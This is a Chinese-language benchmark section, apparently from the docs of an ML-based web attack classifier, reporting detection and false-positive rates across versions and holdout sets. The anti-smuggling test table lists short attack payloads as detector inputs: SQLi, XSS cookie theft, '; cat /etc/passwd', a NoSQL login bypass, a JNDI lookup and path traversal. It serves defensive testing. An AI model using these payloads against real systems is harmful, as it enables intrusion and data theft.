| `AtkDeserialization` | attack | `CWE-502` | **100.00%** | **100.00%** | **1.0000** | 25 | 0 | 0 |
| `AtkJNDI` | attack | `CWE-917` | **100.00%** | **100.00%** | **1.0000** | 18 | 0 | 0 |
| `AtkNoSQLiLDAPi` | attack | `CWE-943` | **100.00%** | **100.00%** | **1.0000** | 18 | 0 | 0 |
| `AtkPathTraversal` | attack | `CWE-22` | **100.00%** | **100.00%** | **1.0000** | 32 | 0 | 0 |
| `AtkSSTI` | attack | `CWE-1336` | **100.00%** | **100.00%** | **1.0000** | 24 | 0 | 0 |
| `AtkXSS` | attack | `CWE-79` | **100.00%** | **100.00%** | **1.0000** | 47 | 0 | 0 |
| `AtkXXE` | attack | `CWE-611` | **100.00%** | **100.00%** | **1.0000** | 18 | 0 | 0 |
| `AtkPromptInjection` | attack | `CWE-1427` | **100.00%** | **95.83%** | **0.9787** | 23 | 0 | 1 |
| `AtkSQLi` | attack | `CWE-89` | **100.00%** | **93.75%** | **0.9677** | 45 | 0 | 3 *(均判为 `SuspiciousObfuscation`，仍检出攻击)* |
| `SuspiciousObfuscation` | attack | `CWE-693` | **86.96%** | **100.00%** | **0.9302** | 20 | 3 | 0 |
| `AtkSSRF` | attack | `CWE-918` | **85.71%** | **100.00%** | **0.9231** | 24 | 4 | 0 |
| `AtkOpenRedirect` | attack | `CWE-601` | **100.00%** | **80.00%** | **0.8889** | 16 | 0 | 4 *(均判为 `AtkSSRF`，仍检出攻击)* |

> **关键补充**：即使将 `128d` 模型直接无损裁剪为 **`m128.Downgrade(64d)`** 部署于极致受限边缘端，**`BenignRegexRule`（`35/35, F1=1.0000`）与 `BenignConfigLog`（`35/35, F1=1.0000`）依然保持 100.00% 零误差识别**！

---

### 5.3 `3,554` 条完全未见 `wild_holdout` 盲测全面对比（`v0.2.3` 基线 vs 本次重训后）

`examples/datasets/wild_github_benchmark.jsonl` 中的 `wild_holdout` 切分（`1,709` 条真实野生攻击 + `1,845` 条真实 `.min.js`/工程源码/含围栏技术文章/大型结构化流量）在本次迭代中**零修改、零接触训练器**：

#### (A) 核心总体指标与分体裁误报率对比

| 盲测指标 / 复杂负样本体裁 | 样本数 | `v0.2.3` 基线 (`9904bcc`) | **本次重训后 (`61-class`)** | 净变化 |
| --- | :---: | :---: | :---: | :---: |
| **野生攻击威胁总检出率 (`IsAttack=true` Recall)** | 1,709 | `91.16%` (`1,558 / 1,709`) | **`92.69%` (`1,584 / 1,709`)** | **`+1.53%`（多检出 `+26` 条，漏报减少 `17.2%`）** |
| **野生攻击精确家族命中率 (Exact Family Acc)** | 1,709 | `77.36%` (`1,322 / 1,709`) | **`78.41%` (`1,340 / 1,709`)** | **`+1.05%`（`+18` 条精确归因）** |
| **野生复杂正常样本总误报率 (`Wild Benign FPR`)** | 1,845 | `0.49%` (`9 / 1,845` FP) | **`0.38%` (`7 / 1,845` FP)** | **`-0.11%`（误报再降 `22.2%`）** |
| **三大高难体裁综合误报率 (`Hard-Triad FPR`)** | 1,323 | `0.68%` (`9 / 1,323` FP) | **`0.53%` (`7 / 1,323` FP)** | **`-0.15%`（历史最优）** |
| ├─ `structured`（OpenAPI / JSON / GraphQL / JWT） | 372 | `0.00%` (`0 / 372`) | **`0.00%` (`0 / 372`)** | 保持 **0 误报** |
| ├─ `prose`（中英文自然语句） | 150 | `0.00%` (`0 / 150`) | **`0.00%` (`0 / 150`)** | 保持 **0 误报** |
| ├─ `source_code`（多语言工程源码文件） | 430 | `0.23%` (`1 / 430`) | **`0.23%` (`1 / 430`)** | 持平 |
| ├─ `tech_article`（含代码块安全研究博客/HTML） | 351 | `0.57%` (`2 / 351`) | **`0.28%` (`1 / 351`)** | **误报减半 (`2 -> 1`)** |
| └─ `minified_js`（`256B ~ 64KB` 生产 `.min.js` 包） | 542 | `1.11%` (`6 / 542`) | **`0.92%` (`5 / 542`)** | **误报下降 (`6 -> 5`，首次压入 `<1%`)** |
| **长文夹带攻击字节区间定位率 (`5KB ~ 48KB`, `N=200`)** | 200 | `96.00%` (`192 / 200`) | **`97.00%` (`194 / 200`)** | **`+1.00%`（检出 `192/200 = 96.00%`）** |

#### (B) 14 大野生攻击家族逐类检出率与精确家族命中率对比

| 攻击家族 (`Attack Category`) | 盲测样本数 | `v0.2.3` 威胁检出率 | **重训后威胁检出率** | `v0.2.3` 精确家族率 | **重训后精确家族率** | 关键改进说明 |
| --- | :---: | :---: | :---: | :---: | :---: | --- |
| **`AtkDeserialization`** | 19 | `15.79%` (3/19) | **`68.42%` (13/19)** | `10.53%` | **`63.16%`** | **检出率暴增 `+52.63%`**（补齐 Java I/O & Groovy/C3P0/ProcessBuilder Gadget） |
| **`AtkCRLF`** | 4 | `75.00%` (3/4) | **`100.00%` (4/4)** | `75.00%` | **`100.00%`** | **`+25.00%` 满分清零**（修复路径前缀 `/%0D%0ASet-Cookie:` 盲区） |
| **`AtkPromptInjection`** | 29 | `37.93%` (11/29) | **`44.83%` (13/29)** | `10.34%` | **`17.24%`** | **`+6.90%`**（均衡 `ClassPromptInjection` 类先验种子） |
| **`AtkOpenRedirect`** | 80 | `85.00%` (68/80) | **`91.25%` (73/80)** | `26.25%` | **`35.00%`** | **`+6.25%` 检出 / `+8.75%` 精确率**（拦截 `/\/domain/` 等伪正则绕过） |
| **`AtkSQLi`** | 194 | `84.54%` (164/194) | **`87.11%` (169/194)** | `81.44%` | **`85.57%`** | **`+2.57%` 检出 / `+4.13%` 精确率**（补齐 PostgreSQL/MSSQL 系统查询原语） |
| **`AtkCMDi`** | 123 | `76.42%` (94/123) | **`78.05%` (96/123)** | `46.34%` | **`50.41%`** | **`+1.63%` 检出 / `+4.07%` 精确率**（补齐首尾换行 `\nid` 短探针） |
| **`AtkXSS`** | 442 | `94.80%` (419/442) | **`95.70%` (423/442)** | `90.27%` | **`93.21%`** | **`+0.90%` 检出 / `+2.94%` 精确率** |
| **`AtkJNDI`** | 9 | `100.00%` (9/9) | **`100.00%` (9/9)** | `100.00%` | **`100.00%`** | 保持 **100% 满分** |
| **`AtkPathTraversal`** | 481 | `99.38%` (478/481) | **`99.38%` (478/481)** | `90.85%` | **`85.24%`** | 保持 **99.38% 检出**（检出无 `%` 变形 `..2f..2fetc2fpasswd` 与 `/.rhosts`） |
| **`AtkSSTI`** | 156 | `97.44%` (152/156) | **`97.44%` (152/156)** | `56.41%` | **`57.69%`** | 保持 **97.44% 检出**，精确率 `+1.28%`（修复 `{{hex_decode(...)}}`） |
| **`AtkSSRF`** | 74 | `95.95%` (71/74) | **`95.95%` (71/74)** | `90.54%` | **`87.84%`** | 保持 **95.95% 检出** |
| **`AtkCodeWebShell`** | 40 | `87.50%` (35/40) | **`87.50%` (35/40)** | `80.00%` | **`80.00%`** | 保持稳定（修复 URL 编码散文 `"the%20files%20%28yep%29"` 误报） |
| `AtkNoSQLiLDAPi` | 8 | `100.00%` (8/8) | `87.50%` (7/8) | `87.50%` | `87.50%` | 精确家族命中率完全持平（`7/8`） |
| `AtkXXE` | 50 | `86.00%` (43/50) | `82.00%` (41/50) | `78.00%` | `76.00%` | 未检出项主要为无外部实体引用的纯 XML 声明头 `<?xml version="1.0"?>` |

#### (C) `wild_holdout` 漏报（FN）白盒根因分布改善对比

| 白盒自动归因类别 | `v0.2.3` 漏报条数 | **重训后漏报条数** | 改善幅度 |
| --- | :---: | :---: | :---: |
| 无已知原语命中（非常规语法变形 / 罕见引擎函数 / 纯模糊字典词） | 57 条 | **34 条** | **减少 `23` 条（`-40.4%`）** |
| 原语弱激活但在多类边界竞争中落入正常形态锚点 | 23 条 | 27 条 | 多出项来自原无原语样本激活后的边缘态 |
| 自然语言 / 技术文章 / 富文本 HTML 抑制器触发（无代码逃逸符的散文） | 19 条 | **18 条** | 减少 `1` 条 |
| 极短单字符 / 微探针（`<= 7B`，缺乏语义上下文） | 15 条 | **14 条** | 减少 `1` 条 |
| 外观等同标准公网 URL/路径（无 `../`、内网 IP 或 `@` 欺骗符） | 11 条 | **7 条** | **减少 `4` 条（`-36.4%`）** |
| 配平结构化 JSON / 正则抑制器触发（缺乏已知危险操作符） | 11 条 | **11 条** | **0 新增正则误抑制漏报** |
| 纯字典路径/文件名枚举（无 `../` 穿越且非内置高敏文件锚点） | 9 条 | 10 条 | 基本持平 |
| 前端压缩混淆 JS / 工程源代码抑制器触发 | 6 条 | **6 条** | 持平 |
| **总漏报数** | **151 条** | **127 条** | **总漏报净减 `24` 条（`-15.9%`）** |

---

### 5.4 全新未见正则/防御规则、无威胁文本块与对抗夹带专项评测（[`secvec_test.go`](../secvec_test.go) `TestBenignRegexAndTextBlockClassificationAndAntiSmuggling`）

| 专项盲测子集 | 样本规模 | 覆盖子类型明细 | 评测要求 | 实测结果 |
| --- | :---: | --- | --- | :---: |
| **1. 正则表达式与安全防御规则集** | **40 条** | 15 条通用校验/环视/命名捕获正则 + 5 条 JS/Envoy `/.../gim` 与 YAML `pattern:` + **20 条内含密集 SQLi/XSS/CMDi/LFI/JNDI/SSTI/XXE/Deser/SSRF 关键字的 OWASP CRS 正则、ModSecurity `SecRule`、Suricata 规则与 YARA 规则** | `IsAttack == false` 且 `CWE == ""` 且 `Tier == T0_Benign` 且精确命中 `BenignRegexRule` | **`40 / 40 (100.00%)`，0 误报，0 CWE 污染** |
| **2. 无威胁配置/日志/运维文本块集** | **30 条** | 12 条 INI/Systemd/Sysctl/Nginx/HAProxy/Robots/Spring/Prometheus/YAML/Redis/EditorConfig 配置块（含 `127.0.0.1`、`select_timeout`、`union-east-2`）+ 10 条 ISO-8601/`logfmt`/Logrus/Syslog/Nginx & Envoy 访问日志 + 8 条 `kubectl`/`docker ps`/`top`/`netstat`/`df` CLI 状态表与节点健康块 | `IsAttack == false` 且 `CWE == ""` 且 `Tier == T0_Benign` 且精确命中 `BenignConfigLog` | **`30 / 30 (100.00%)`，0 误报，0 CWE 污染** |
| **3. HTTP 管理接口（Form + JSON）端到端提交** | **2 组完整报文** | `POST /api/v1/waf/custom-rules`（URL 编码表单）与 `POST /api/v1/waf/custom-rules-json`（`application/json` 含 `\\n` 转义配置、Suricata 规则与含 `127.0.0.1:5432` 的 `docker ps` 快照） | `AnalyzeHTTP` 返回 `len(ParamHits) == 0` | **`0 ParamHits (100% 干净放行)`** |
| **4. 正则/配置/日志外壳对抗夹带集（Anti-Smuggling）** | **32 条** | `^1' UNION ALL SELECT...--$`、`/<script>alert(document.cookie)</script>/i`、`^<svg onload=alert(1+1)>$`、`/<img src=x onerror=confirm(1+1)>/i`、Suricata/SecRule/YARA 提前闭合后拼接 Shell/XSS、`/../../../etc/passwd`、`; cat /etc/passwd \| [a-z0-9]+`、`username[$ne]=admin&password[$regex]=^.*$`、`^${${lower:j}ndi:...}$`、INI 配置夹带 `UNION SELECT`、日志字段夹带 `${jndi:...}` 与 `<svg onload=...>` 等 | `IsAttack == true` 且 `CWE != ""`（严禁被新抑制器洗白） | **`32 / 32 (100.00% 检出，0 绕过)`** |

---

### 5.5 `hack-skills + PayloadsAllTheThings` 实战 Holdout 与性能/零分配保持验证

- **`examples/02_train_and_eval`（`N = 34` 跨 15 类真实利用与高迷惑难负例 Holdout）**：
  - 从零现场训练 128d 模型：**`Overall Acc = 100.00%`、`All Macro-F1 = 1.0000`、`Benign FPR = 0.00% (0/8)`、`Hard-Neg FPR = 0.00% (0/6)`**；
  - 内置 `DefaultPayloadModel (128d)`：**`Overall Acc = 100.00%`、`All Macro-F1 = 1.0000`、`Benign FPR = 0.00%`、`Hard-Neg FPR = 0.00%`**（含 `O:11:"GuzzleGadget":...<?php system(...)?>` 精准归因 `AtkDeserialization`）。
- **热路径零堆分配与 `64KB` 流式防 DDoS 线速保持（`CGO_ENABLED=1`）**：
  - `EmbedPayload2x` + `PredictFast2x` 端到端热路径维持 **`0 B/op, 0 allocs/op`**；
  - `minirehs/ragel` 编译态引擎维持 **`NumAlwaysOn == 0`**（100% Teddy SIMD 预过滤）与双生存在门控库 `gateDB`（`<= 512` 模式位掩码），`64KB` 干净/高密对抗/子链洪泛吞吐与 `EdgeGuard` 短路熔断性能 **0 回退**。

---

## 6. `v0.2.6` 混合引擎架构升级、数据清洗闭环与四代演进实测总结

在 `v0.2.6` 中，我们在**严格锁死 `256` 维索引定义与 `PVec(64) ⊂ PVec2x(128) ⊂ PVec4x(256)` 套娃前缀恒等**且**零接触任何 Holdout / `wild_holdout` / `is_needle`** 的前提下，完成了从单遍维度生成复杂度优化、大模型交叉验真清洗、白盒跨类消歧到混合分类引擎的全链路升级（百万级扩展 SOP 详见 [`docs/DATA_CLEANING_AND_EXPANSION_GUIDE.md`](./DATA_CLEANING_AND_EXPANSION_GUIDE.md)）：

1. **维度生成复杂度降低（`DissectHTTP` 提速 `2.7×`）**：精简多遍冗余扫描与临时切片分配，`DissectHTTPFlow2x128` 单流耗时降至 **`10.67 µs/op`**（堆分配从 `75 allocs/op` 降至 **`9 allocs/op`**），`EmbedPayload` / `EmbedPayload2x` 稳定 **`~9.80 µs/op`（`0 B/op · 0 allocs/op`）**。
2. **`DeepV3 + C99 无分支对称决策树残差集成`（Matryoshka Oblivious GBDT Hybrid）**：
   - 在 `DeepV3`（低秩 DCN-v2 Cross `R=16` + 双层 ResSiLU + Sub-Center ArcFace `K=3`）之上叠加 **`56` 棵深度 `D=5` 的对称决策树**（无分支位运算寻址 `leaf = (leaf << 1) | (x[f] > thr)`），以二阶牛顿梯度提升专克 `.min.js`/工程源码高抑制器与攻击字面量并存的尖锐边界；
   - 前一半对称树严格仅分裂 `[0..63]` 核心维，`Model.Downgrade(64)` 自动裁剪保留 **`40` 棵套娃前缀树**（内置 Holdout `0.00%` 误报），C99 AVX2+FMA 与纯 Go 推理预测 100% 一致且置信度误差 **`< 1e-4`**，单次 `PredictFast2x` 仅 **`3.52 µs/op`（`0 allocs/op`）**。
3. **混淆对非对称排斥损失 + 双阶段温度/Neyman-Pearson 偏置校准**：
   - 针对高频混淆对（`AtkOpenRedirect ↔ AtkSSRF`、`AtkCMDi ↔ AtkPathTraversal`、`AtkSSTI ↔ AtkCodeWebShell`、`BenignCodeJS/MarkupDoc → Attack`）施加非对称排斥惩罚；
   - 在 `2,813` 条独立 `calibration` 集上依次运行 `CalibrateAttackTemperature` 与 `CalibrateNeymanPearsonBiases`（零新增良性/硬负样本误报硬约束）。
4. **`wild_holdout`（`3,554` 条完全未见盲测集）四代演进实测对比**：

| 演进阶段 | 野生攻击总检出率 (`N=1,709`) | 精确 CWE 归类率 (`N=1,709`) | 野生复杂良性总误报率 (`N=1,845`) | `.min.js` 误报率 (`N=542`) | `source_code` / `prose` / `structured` 误报率 | 长文档非围栏 Needle 检出 (`N=200`) |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: |
| **`v0.2.5` 基线** | `93.45%` (`1,597`) | `84.79%` (`1,449`) | `0.38%` (`7/1,845`) | `0.92%` (`5/542`) | `0.00%` / `0.67%` / `0.00%` | `98.50%` (`197/200`) |
| **第 1 轮数据清洗版** | `94.27%` (`1,611`) | `85.31%` (`1,458`) | `0.33%` (`6/1,845`) | `0.74%` (`4/542`) | `0.00%` / `0.00%` / `0.00%` | `98.00%` (`196/200`) |
| **第 2 轮 128d 白盒 + 红蓝孪生 (`DeepV3`)** | `95.03%` (`1,624`) | `88.36%` (`1,510`) | `0.22%` (`4/1,845`) | `0.37%` (`2/542`) | `0.00%` / `0.00%` / `0.00%` | `98.00%` (`196/200`) |
| **`v0.2.6` 终版 (`DeepV3 + 56×D5 GBDT + NP`)** | **`95.20%` (`1,627`)** | **`88.59%` (`1,514`)** | **`0.22%` (`4/1,845`)** | **`0.37%` (`2/542`)** | **`0.00%` / `0.00%` / `0.00%`** | **`98.00%` (`196/200`)** |

   - **核心跨类消歧跃升（`v0.2.5 → v0.2.6`）**：`AtkOpenRedirect` 精确 CWE 归类率从 `31.25%` 跃升至 **`85.00%`（`+53.75pp`）**，检出率达 **`96.25%`**；`AtkCMDi` 检出率从 `73.17%` 提升至 **`86.18%`（`+13.01pp`）**；`AtkSSTI` 精确归类达 **`96.15%`**（检出 **`98.72%`**）；`AtkXXE` 检出率达 **`90.00%`**（精确 **`86.00%`**）；`AtkPromptInjection` 检出率从 `37.93%` 提升至 **`48.28%`**（精确 **`31.03%`**）。
   - **全栈双边 HTTP 交互流（`2,886` 条未见路由隔离外部盲测集）**：`ResponseClass` 与 `TrafficClass` 双双达成 **`100.00%` 准确率 / `0.00%` 误报率**，`RequestClass` 达成 **`99.22%` 准确率 / `100.00%` 攻击召回 / `0.00%` 良性与硬负例误报率**。
